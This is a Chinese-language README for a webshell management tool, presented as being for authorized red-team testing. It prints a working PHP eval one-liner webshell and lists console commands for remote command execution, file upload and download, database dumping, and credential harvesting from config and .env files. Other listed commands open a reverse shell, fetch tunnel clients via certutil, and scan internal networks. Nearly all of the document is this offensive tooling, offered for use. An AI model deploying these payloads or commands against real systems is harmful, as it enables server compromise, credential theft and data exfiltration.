# webshell-manager — WebShell 管理端

红队授权测试用：**命令执行、文件上传下载、数据库连接、端口转发** 一体化管理端。

## 目录结构

```
webshell-manager/
├── run.py              # 直接运行入口
├── shell/
│   ├── shell.py        # 一句话木马载荷（PHP/ASP/ASPX/JSP）
│   ├── connector.py    # 管理端 <-> shell HTTP 通信
│   ├── database.py     # 数据库连接/查询/导出/凭据搜索
│   ├── tunnel.py       # 端口转发/反向 shell/内网扫描
│   └── manager.py      # 交互式控制台
└── tests/
```

## 使用

### 1. 生成一句话木马

```bash
python run.py --gen --type eval
# 输出: <?php @eval($_POST['c']);?>
```

支持类型：`eval` / `system` / `base64` / `asp` / `aspx` / `jsp`

### 2. 交互式管理

```bash
python run.py http://target.com/shell.php --cookie "PHPSESSID=xxx"
```

进入控制台后可用命令：

```
exec <cmd>          执行系统命令
whoami / sysinfo    当前用户 / 系统信息
ls [路径] / cd      列目录 / 切目录
read <远程文件>      读取文件
upload <本地> <远程> 上传文件
download <远程> <本地> 下载文件
mysql <host> <user> <pass> [db]   连接 MySQL
query <host> <user> <pass> <sql>  执行 SQL
dumpdb <host> <user> <pass> <db> <out>  导出数据库
findcreds           搜索数据库凭据
tools               检测目标机可用工具
revshell <lhost> <lport>  反向 shell
fetch <url>         下载隧道客户端
scan <子网> [端口]   内网存活主机扫描
exit                退出
```

### 3. 单次命令（非交互）

```bash
python run.py http://target.com/shell.php --cmd "whoami"
```

## 核心能力

| 能力 | 实现 |
|------|------|
| 命令执行 | POST 参数 `c` 传给 eval/system，回读 stdout |
| 文件上传 | 本地读二进制 → base64 → PowerShell/`base64 -d` 写远程 |
| 文件下载 | 远程 base64 → 本地解码落盘 |
| 数据库 | 命令行 `mysql`/`mysqldump`，支持连接/查询/导出 |
| 凭据搜索 | 扫描 config.php / wp-config.php / .env / web.config |
| 端口转发 | 反向 shell、chisel 客户端下发、certutil 下载 |
| 内网扫描 | PowerShell Test-NetConnection 扫存活主机 |
